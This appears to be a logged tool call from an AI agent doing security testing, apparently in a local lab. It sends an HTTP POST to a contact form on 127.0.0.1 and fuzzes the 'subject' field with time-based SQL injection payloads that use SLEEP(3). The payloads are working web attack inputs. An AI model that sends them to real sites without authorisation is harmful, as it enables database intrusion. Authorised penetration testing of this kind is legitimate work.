# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"email":"a@b.com","fullname":"test","phone":"123","subject":"{{params(sub)}}"},"fuzztag":true,"max-body-size":300,"max-requests":3,"method":"POST","redirect-times":0,"url":"http://127.0.0.1:32867/send.php","variables":{"sub":["zzz","zzz' AND (SELECT SLEEP(3)) AND 'a'='a","zzz' AND (SELECT SLEEP(0)) AND 'a'='a"]}},"identifier":"sqli_time_based"}
```

